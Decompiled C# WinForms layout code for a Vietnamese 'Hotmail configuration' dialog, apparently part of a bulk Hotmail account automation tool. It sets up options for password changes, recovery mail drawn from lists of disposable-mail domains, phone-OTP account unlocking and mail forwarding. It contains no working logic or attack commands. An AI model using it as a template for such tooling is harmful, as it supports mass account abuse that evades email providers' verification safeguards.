		grThemMailKhoiPhuc.Location = new System.Drawing.Point(382, 55);
		grThemMailKhoiPhuc.Name = "grThemMailKhoiPhuc";
		grThemMailKhoiPhuc.Size = new System.Drawing.Size(350, 234);
		grThemMailKhoiPhuc.TabIndex = 204;
		grThemMailKhoiPhuc.TabStop = false;
		grThemMailKhoiPhuc.Text = "Thêm mail khôi phục";
		BFBD40A6.Anchor = System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Bottom | System.Windows.Forms.AnchorStyles.Left;
		BFBD40A6.BorderStyle = System.Windows.Forms.BorderStyle.FixedSingle;
		BFBD40A6.Controls.Add(E495682C);
		BFBD40A6.Controls.Add(cbbDomainMailtula);
		BFBD40A6.Controls.Add(BE9857B0);
		BFBD40A6.Controls.Add(lblDomainGenerator);
		BFBD40A6.Controls.Add(lblDomainMoakt);
		BFBD40A6.Controls.Add(A495ED8B);
		BFBD40A6.Controls.Add(DB2DA82D);
		BFBD40A6.Controls.Add(cbbDomainGetnada);
		BFBD40A6.Location = new System.Drawing.Point(9, 135);
		BFBD40A6.Name = "panel2";
		BFBD40A6.Size = new System.Drawing.Size(333, 92);
		BFBD40A6.TabIndex = 208;
		E495682C.AutoSize = true;
		E495682C.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 163);
		E495682C.Location = new System.Drawing.Point(4, 95);
		E495682C.Name = "lblDomainMailtula";
		E495682C.Size = new System.Drawing.Size(104, 16);
		E495682C.TabIndex = 204;
		E495682C.Text = "Domain mailtula:";
		cbbDomainMailtula.Cursor = System.Windows.Forms.Cursors.Hand;
		cbbDomainMailtula.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
		cbbDomainMailtula.FormattingEnabled = true;
		cbbDomainMailtula.Items.AddRange(new object[4] { "mailtula.com", "mailtula.live", "tulasub.com", "inboxbear.xyz" });
		cbbDomainMailtula.Location = new System.Drawing.Point(121, 92);
		cbbDomainMailtula.Name = "cbbDomainMailtula";
		cbbDomainMailtula.Size = new System.Drawing.Size(206, 24);
		cbbDomainMailtula.TabIndex = 203;
		BE9857B0.Location = new System.Drawing.Point(121, 63);
		BE9857B0.Name = "txtDomainGenerator";
		BE9857B0.Size = new System.Drawing.Size(206, 23);
		BE9857B0.TabIndex = 34;
		lblDomainGenerator.AutoSize = true;
		lblDomainGenerator.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 163);
		lblDomainGenerator.Location = new System.Drawing.Point(4, 66);
		lblDomainGenerator.Name = "lblDomainGenerator";
		lblDomainGenerator.Size = new System.Drawing.Size(115, 16);
		lblDomainGenerator.TabIndex = 202;
		lblDomainGenerator.Text = "Domain generator:";
		lblDomainMoakt.AutoSize = true;
		lblDomainMoakt.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 163);
		lblDomainMoakt.Location = new System.Drawing.Point(4, 37);
		lblDomainMoakt.Name = "lblDomainMoakt";
		lblDomainMoakt.Size = new System.Drawing.Size(94, 16);
		lblDomainMoakt.TabIndex = 202;
		lblDomainMoakt.Text = "Domain moakt:";
		A495ED8B.AutoSize = true;
		A495ED8B.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 163);
		A495ED8B.Location = new System.Drawing.Point(4, 8);
		A495ED8B.Name = "lblDomainGetnada";
		A495ED8B.Size = new System.Drawing.Size(105, 16);
		A495ED8B.TabIndex = 202;
		A495ED8B.Text = "Domain getnada:";
		DB2DA82D.Cursor = System.Windows.Forms.Cursors.Hand;
		DB2DA82D.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
		DB2DA82D.FormattingEnabled = true;
		DB2DA82D.Items.AddRange(new object[13]
		{
			"teml.net", "tmpeml.com", "tmpbox.net", "moakt.cc", "disbox.net", "tmpmail.org", "tmpmail.net", "tmails.net", "disbox.org", "moakt.co",
			"moakt.ws", "tmail.ws", "bareed.ws"
		});
		DB2DA82D.Location = new System.Drawing.Point(121, 34);
		DB2DA82D.Name = "cbbDomainMoakt";
		DB2DA82D.Size = new System.Drawing.Size(206, 24);
		DB2DA82D.TabIndex = 201;
		cbbDomainGetnada.Cursor = System.Windows.Forms.Cursors.Hand;
		cbbDomainGetnada.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
		cbbDomainGetnada.FormattingEnabled = true;
		cbbDomainGetnada.Location = new System.Drawing.Point(121, 5);
		cbbDomainGetnada.Name = "cbbDomainGetnada";
		cbbDomainGetnada.Size = new System.Drawing.Size(206, 24);
		cbbDomainGetnada.TabIndex = 199;
		B32ABD06.AutoSize = true;
		B32ABD06.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 163);
		B32ABD06.Location = new System.Drawing.Point(5, 109);
		B32ABD06.Name = "label3";
		B32ABD06.Size = new System.Drawing.Size(93, 16);
		B32ABD06.TabIndex = 207;
		B32ABD06.Text = "Chọn loại mail:";
		cbbTypeEmail.Cursor = System.Windows.Forms.Cursors.Hand;
		cbbTypeEmail.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
		cbbTypeEmail.FormattingEnabled = true;
		cbbTypeEmail.Location = new System.Drawing.Point(131, 106);
		cbbTypeEmail.Name = "cbbTypeEmail";
		cbbTypeEmail.Size = new System.Drawing.Size(211, 24);
		cbbTypeEmail.TabIndex = 206;
		cbbTypeEmail.SelectedIndexChanged += new System.EventHandler(cbbTypeEmail_SelectedIndexChanged);
		button2.Cursor = System.Windows.Forms.Cursors.Hand;
		button2.Location = new System.Drawing.Point(189, 77);
		button2.Name = "button2";
		button2.Size = new System.Drawing.Size(153, 25);
		button2.TabIndex = 205;
		button2.Text = "Proxy (get otp getnada)";
		button2.UseVisualStyleBackColor = true;
		button2.Click += new System.EventHandler(button2_Click);
		D20AF784.AutoSize = true;
		D20AF784.Cursor = System.Windows.Forms.Cursors.Hand;
		D20AF784.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 0);
		D20AF784.Location = new System.Drawing.Point(6, 323);
		D20AF784.Name = "ckbXoaMailKhoiPhucCu";
		D20AF784.Size = new System.Drawing.Size(151, 20);
		D20AF784.TabIndex = 8;
		D20AF784.Text = "Xóa mail khôi phục cũ";
		D20AF784.UseVisualStyleBackColor = true;
		ckbThemKyTuGetnada.AutoSize = true;
		ckbThemKyTuGetnada.Cursor = System.Windows.Forms.Cursors.Hand;
		ckbThemKyTuGetnada.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 0);
		ckbThemKyTuGetnada.Location = new System.Drawing.Point(6, 18);
		ckbThemKyTuGetnada.Name = "ckbThemKyTuGetnada";
		ckbThemKyTuGetnada.Size = new System.Drawing.Size(190, 20);
		ckbThemKyTuGetnada.TabIndex = 8;
		ckbThemKyTuGetnada.Text = "Thêm kí tự vào cuối hotmail:";
		ckbThemKyTuGetnada.UseVisualStyleBackColor = true;
		ckbThemKyTuGetnada.CheckedChanged += new System.EventHandler(A98DC909);
		plThemKyTuGetnada.BorderStyle = System.Windows.Forms.BorderStyle.FixedSingle;
		plThemKyTuGetnada.Controls.Add(cbbTypeKyTuHotmail);
		plThemKyTuGetnada.Controls.Add(D1202CAE);
		plThemKyTuGetnada.Location = new System.Drawing.Point(9, 39);
		plThemKyTuGetnada.Name = "plThemKyTuGetnada";
		plThemKyTuGetnada.Size = new System.Drawing.Size(333, 33);
		plThemKyTuGetnada.TabIndex = 9;
		cbbTypeKyTuHotmail.Cursor = System.Windows.Forms.Cursors.Hand;
		cbbTypeKyTuHotmail.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
		cbbTypeKyTuHotmail.FormattingEnabled = true;
		cbbTypeKyTuHotmail.Location = new System.Drawing.Point(3, 4);
		cbbTypeKyTuHotmail.Name = "cbbTypeKyTuHotmail";
		cbbTypeKyTuHotmail.Size = new System.Drawing.Size(112, 24);
		cbbTypeKyTuHotmail.TabIndex = 33;
		cbbTypeKyTuHotmail.SelectedIndexChanged += new System.EventHandler(cbbTypeKyTuHotmail_SelectedIndexChanged);
		D1202CAE.Location = new System.Drawing.Point(121, 4);
		D1202CAE.Name = "txtKyTuChiDinh";
		D1202CAE.Size = new System.Drawing.Size(206, 23);
		D1202CAE.TabIndex = 7;
		B2361497.AutoSize = true;
		B2361497.Location = new System.Drawing.Point(5, 80);
		B2361497.Name = "label1";
		B2361497.Size = new System.Drawing.Size(123, 16);
		B2361497.TabIndex = 201;
		B2361497.Text = "Timeout get otp (s):";
		C3B9B797.Location = new System.Drawing.Point(131, 78);
		C3B9B797.Maximum = new decimal(new int[4] { 999999, 0, 0, 0 });
		C3B9B797.Name = "nudTimeoutGetOtpGetnada";
		C3B9B797.Size = new System.Drawing.Size(56, 23);
		C3B9B797.TabIndex = 202;
		E90724BA.Controls.Add(txtPassChiDinh);
		E90724BA.Controls.Add(rbPassChiDinh);
		E90724BA.Controls.Add(F7B14023);
		E90724BA.Location = new System.Drawing.Point(30, 212);
		E90724BA.Name = "grDoiPassHotmail";
		E90724BA.Size = new System.Drawing.Size(346, 77);
		E90724BA.TabIndex = 203;
		E90724BA.TabStop = false;
		E90724BA.Text = "Đổi mật khẩu hotmail";
		txtPassChiDinh.Location = new System.Drawing.Point(147, 47);
		txtPassChiDinh.Name = "txtPassChiDinh";
		txtPassChiDinh.Size = new System.Drawing.Size(195, 23);
		txtPassChiDinh.TabIndex = 7;
		rbPassChiDinh.AutoSize = true;
		rbPassChiDinh.Cursor = System.Windows.Forms.Cursors.Hand;
		rbPassChiDinh.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 0);
		rbPassChiDinh.Location = new System.Drawing.Point(6, 48);
		rbPassChiDinh.Name = "rbPassChiDinh";
		rbPassChiDinh.Size = new System.Drawing.Size(125, 20);
		rbPassChiDinh.TabIndex = 6;
		rbPassChiDinh.TabStop = true;
		rbPassChiDinh.Text = "Mật khẩu chỉ định";
		rbPassChiDinh.UseVisualStyleBackColor = true;
		rbPassChiDinh.CheckedChanged += new System.EventHandler(CD15B296);
		F7B14023.AutoSize = true;
		F7B14023.Cursor = System.Windows.Forms.Cursors.Hand;
		F7B14023.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 0);
		F7B14023.Location = new System.Drawing.Point(6, 22);
		F7B14023.Name = "rbPassRandom";
		F7B14023.Size = new System.Drawing.Size(144, 20);
		F7B14023.TabIndex = 5;
		F7B14023.TabStop = true;
		F7B14023.Text = "Mật khẩu ngẫu nhiên";
		F7B14023.UseVisualStyleBackColor = true;
		grLoginHotmail.Controls.Add(E39C93A5);
		grLoginHotmail.Controls.Add(CF1E6938);
		grLoginHotmail.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 0);
		grLoginHotmail.Location = new System.Drawing.Point(30, 160);
		grLoginHotmail.Name = "grLoginHotmail";
		grLoginHotmail.Size = new System.Drawing.Size(346, 46);
		grLoginHotmail.TabIndex = 205;
		grLoginHotmail.TabStop = false;
		grLoginHotmail.Text = "Login hotmail";
		E39C93A5.AutoSize = true;
		E39C93A5.Cursor = System.Windows.Forms.Cursors.Hand;
		E39C93A5.Location = new System.Drawing.Point(229, 22);
		E39C93A5.Name = "ckbGetOAuth2";
		E39C93A5.Size = new System.Drawing.Size(110, 20);
		E39C93A5.TabIndex = 33;
		E39C93A5.Text = "Enable OAuth2";
		E39C93A5.UseVisualStyleBackColor = true;
		CF1E6938.AutoSize = true;
		CF1E6938.Cursor = System.Windows.Forms.Cursors.Hand;
		CF1E6938.Location = new System.Drawing.Point(7, 22);
		CF1E6938.Name = "ckbCloseChrome";
		CF1E6938.Size = new System.Drawing.Size(211, 20);
		CF1E6938.TabIndex = 32;
		CF1E6938.Text = "Đóng chrome sau khi đăng nhập";
		CF1E6938.UseVisualStyleBackColor = true;
		D60D168F.Controls.Add(txtJunkEmail);
		D60D168F.Controls.Add(label6);
		D60D168F.Location = new System.Drawing.Point(382, 528);
		D60D168F.Name = "grAddJunkEmail";
		D60D168F.Size = new System.Drawing.Size(350, 52);
		D60D168F.TabIndex = 204;
		D60D168F.TabStop = false;
		D60D168F.Text = "Add Junk Email";
		txtJunkEmail.Location = new System.Drawing.Point(131, 22);
		txtJunkEmail.Name = "txtJunkEmail";
		txtJunkEmail.Size = new System.Drawing.Size(211, 23);
		txtJunkEmail.TabIndex = 34;
		label6.AutoSize = true;
		label6.Location = new System.Drawing.Point(8, 25);
		label6.Name = "label6";
		label6.Size = new System.Drawing.Size(76, 16);
		label6.TabIndex = 201;
		label6.Text = "Nhập email:";
		F28B6005.Controls.Add(txtMailForward);
		F28B6005.Controls.Add(label2);
		F28B6005.Location = new System.Drawing.Point(382, 470);
		F28B6005.Name = "grForwardMail";
		F28B6005.Size = new System.Drawing.Size(350, 52);
		F28B6005.TabIndex = 204;
		F28B6005.TabStop = false;
		F28B6005.Text = "Forward Mail";
		txtMailForward.Location = new System.Drawing.Point(131, 22);
		txtMailForward.Name = "txtMailForward";
		txtMailForward.Size = new System.Drawing.Size(211, 23);
		txtMailForward.TabIndex = 34;
		label2.AutoSize = true;
		label2.Location = new System.Drawing.Point(8, 25);
		label2.Name = "label2";
		label2.Size = new System.Drawing.Size(76, 16);
		label2.TabIndex = 201;
		label2.Text = "Nhập email:";
		grUnlockHotmail.Controls.Add(D788B832);
		grUnlockHotmail.Controls.Add(cbbTypePhone);
		grUnlockHotmail.Controls.Add(A2A05E09);
		grUnlockHotmail.Controls.Add(btnNhapSdt);
		grUnlockHotmail.Controls.Add(A89A300C);
		grUnlockHotmail.Controls.Add(label5);
		grUnlockHotmail.Controls.Add(nudTimeoutGetOtpPhone);
		grUnlockHotmail.Controls.Add(FDA0DB00);
		grUnlockHotmail.Location = new System.Drawing.Point(30, 470);
		grUnlockHotmail.Name = "grUnlockHotmail";
		grUnlockHotmail.Size = new System.Drawing.Size(346, 131);
		grUnlockHotmail.TabIndex = 204;
		grUnlockHotmail.TabStop = false;
		grUnlockHotmail.Text = "Unlock hotmail";
		D788B832.AutoSize = true;
		D788B832.Cursor = System.Windows.Forms.Cursors.Hand;
		D788B832.Location = new System.Drawing.Point(6, 108);
		D788B832.Name = "ckbThemMailKhoiPhuc";
		D788B832.Size = new System.Drawing.Size(145, 20);
		D788B832.TabIndex = 202;
		D788B832.Text = "Thêm mail khôi phục";
		D788B832.UseVisualStyleBackColor = true;
		cbbTypePhone.Cursor = System.Windows.Forms.Cursors.Hand;
		cbbTypePhone.DropDownStyle = System.Windows.Forms.ComboBoxStyle.DropDownList;
		cbbTypePhone.DropDownWidth = 200;
		cbbTypePhone.FormattingEnabled = true;
		cbbTypePhone.Location = new System.Drawing.Point(6, 22);
		cbbTypePhone.Name = "cbbTypePhone";
		cbbTypePhone.Size = new System.Drawing.Size(135, 24);
		cbbTypePhone.TabIndex = 193;
		cbbTypePhone.SelectedIndexChanged += new System.EventHandler(C4973790);
		A2A05E09.Location = new System.Drawing.Point(147, 23);
		A2A05E09.Name = "txtApiPhone";
		A2A05E09.Size = new System.Drawing.Size(195, 23);
		A2A05E09.TabIndex = 34;
		A2A05E09.Click += new System.EventHandler(D682593A);
		btnNhapSdt.Cursor = System.Windows.Forms.Cursors.Hand;
		btnNhapSdt.Location = new System.Drawing.Point(209, 51);
		btnNhapSdt.Name = "btnNhapSdt";
		btnNhapSdt.Size = new System.Drawing.Size(133, 25);
		btnNhapSdt.TabIndex = 205;
		btnNhapSdt.Text = "Nhập số điện thoại";
		btnNhapSdt.UseVisualStyleBackColor = true;
		btnNhapSdt.Click += new System.EventHandler(BD337426);
		A89A300C.Location = new System.Drawing.Point(147, 52);
		A89A300C.Maximum = new decimal(new int[4] { 999999, 0, 0, 0 });
		A89A300C.Name = "nudCountGetPhone";
		A89A300C.Size = new System.Drawing.Size(56, 23);
		A89A300C.TabIndex = 38;
		label5.AutoSize = true;
		label5.Location = new System.Drawing.Point(3, 54);
		label5.Name = "label5";
		label5.Size = new System.Drawing.Size(137, 16);
		label5.TabIndex = 201;
		label5.Text = "Giới hạn số lần lấy sđt:";
		nudTimeoutGetOtpPhone.Location = new System.Drawing.Point(147, 81);
		nudTimeoutGetOtpPhone.Maximum = new decimal(new int[4] { 999999, 0, 0, 0 });
		nudTimeoutGetOtpPhone.Name = "nudTimeoutGetOtpPhone";
		nudTimeoutGetOtpPhone.Size = new System.Drawing.Size(56, 23);
		nudTimeoutGetOtpPhone.TabIndex = 38;
		FDA0DB00.AutoSize = true;
		FDA0DB00.Location = new System.Drawing.Point(3, 83);
		FDA0DB00.Name = "label4";
		FDA0DB00.Size = new System.Drawing.Size(123, 16);
		FDA0DB00.TabIndex = 201;
		FDA0DB00.Text = "Timeout get otp (s):";
		btnCancel.Anchor = System.Windows.Forms.AnchorStyles.Bottom;
		btnCancel.BackColor = System.Drawing.Color.Maroon;
		btnCancel.Cursor = System.Windows.Forms.Cursors.Hand;
		btnCancel.FlatAppearance.BorderSize = 0;
		btnCancel.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
		btnCancel.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, 0);
		btnCancel.ForeColor = System.Drawing.Color.White;
		btnCancel.Location = new System.Drawing.Point(382, 305);
		btnCancel.Name = "btnCancel";
		btnCancel.Size = new System.Drawing.Size(92, 29);
		btnCancel.TabIndex = 10;
		btnCancel.Text = "Đóng";
		btnCancel.UseVisualStyleBackColor = false;
		btnCancel.Click += new System.EventHandler(btnCancel_Click);
		AE99D290.Anchor = System.Windows.Forms.AnchorStyles.Bottom;
		AE99D290.BackColor = System.Drawing.Color.FromArgb(53, 120, 229);
		AE99D290.Cursor = System.Windows.Forms.Cursors.Hand;
		AE99D290.FlatAppearance.BorderSize = 0;
		AE99D290.FlatStyle = System.Windows.Forms.FlatStyle.Flat;
		AE99D290.Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Bold, System.Drawing.GraphicsUnit.Point, 0);
		AE99D290.ForeColor = System.Drawing.Color.White;
		AE99D290.Location = new System.Drawing.Point(284, 305);
		AE99D290.Name = "btnAdd";
		AE99D290.Size = new System.Drawing.Size(92, 29);
		AE99D290.TabIndex = 9;
		AE99D290.Text = "Lưu";
		AE99D290.UseVisualStyleBackColor = false;
		AE99D290.Click += new System.EventHandler(AE99D290_Click);
		DB9EBE02.Anchor = System.Windows.Forms.AnchorStyles.Top | System.Windows.Forms.AnchorStyles.Left | System.Windows.Forms.AnchorStyles.Right;
		DB9EBE02.BackColor = System.Drawing.Color.White;
		DB9EBE02.BorderRadius = 0;
		DB9EBE02.BottomSahddow = true;
		DB9EBE02.color = System.Drawing.Color.DarkViolet;
		DB9EBE02.Controls.Add(pnlHeader);
		DB9EBE02.LeftSahddow = false;
		DB9EBE02.Location = new System.Drawing.Point(1, 0);
		DB9EBE02.Name = "bunifuCards1";
		DB9EBE02.RightSahddow = true;
		DB9EBE02.ShadowDepth = 20;
		DB9EBE02.Size = new System.Drawing.Size(764, 37);
		DB9EBE02.TabIndex = 28;
		base.AutoScaleMode = System.Windows.Forms.AutoScaleMode.None;
		base.ClientSize = new System.Drawing.Size(767, 349);
		base.Controls.Add(panel1);
		Font = new System.Drawing.Font("Tahoma", 9.75f, System.Drawing.FontStyle.Regular, System.Drawing.GraphicsUnit.Point, 0);
		base.FormBorderStyle = System.Windows.Forms.FormBorderStyle.None;
		base.Margin = new System.Windows.Forms.Padding(3, 4, 3, 4);
		base.Name = "fCauHinhHotmail";
		base.StartPosition = System.Windows.Forms.FormStartPosition.CenterParent;
		Text = "Cấu hình tương tác";
		base.Load += new System.EventHandler(B6B4E610);
		pnlHeader.ResumeLayout(false);
		((System.ComponentModel.ISupportInitialize)F1A92F81).EndInit();
		panel1.ResumeLayout(false);
		groupBox1.ResumeLayout(false);
		groupBox1.PerformLayout();
		grThemMailKhoiPhuc.ResumeLayout(false);
		grThemMailKhoiPhuc.PerformLayout();
		BFBD40A6.ResumeLayout(false);
		BFBD40A6.PerformLayout();
		plThemKyTuGetnada.ResumeLayout(false);
		plThemKyTuGetnada.PerformLayout();
		((System.ComponentModel.ISupportInitialize)C3B9B797).EndInit();
		E90724BA.ResumeLayout(false);
		E90724BA.PerformLayout();
		grLoginHotmail.ResumeLayout(false);
		grLoginHotmail.PerformLayout();
		D60D168F.ResumeLayout(false);
		D60D168F.PerformLayout();
		F28B6005.ResumeLayout(false);
		F28B6005.PerformLayout();
		grUnlockHotmail.ResumeLayout(false);
		grUnlockHotmail.PerformLayout();
		((System.ComponentModel.ISupportInitialize)A89A300C).EndInit();
		((System.ComponentModel.ISupportInitialize)nudTimeoutGetOtpPhone).EndInit();
		DB9EBE02.ResumeLayout(false);
		ResumeLayout(false);
	}
}
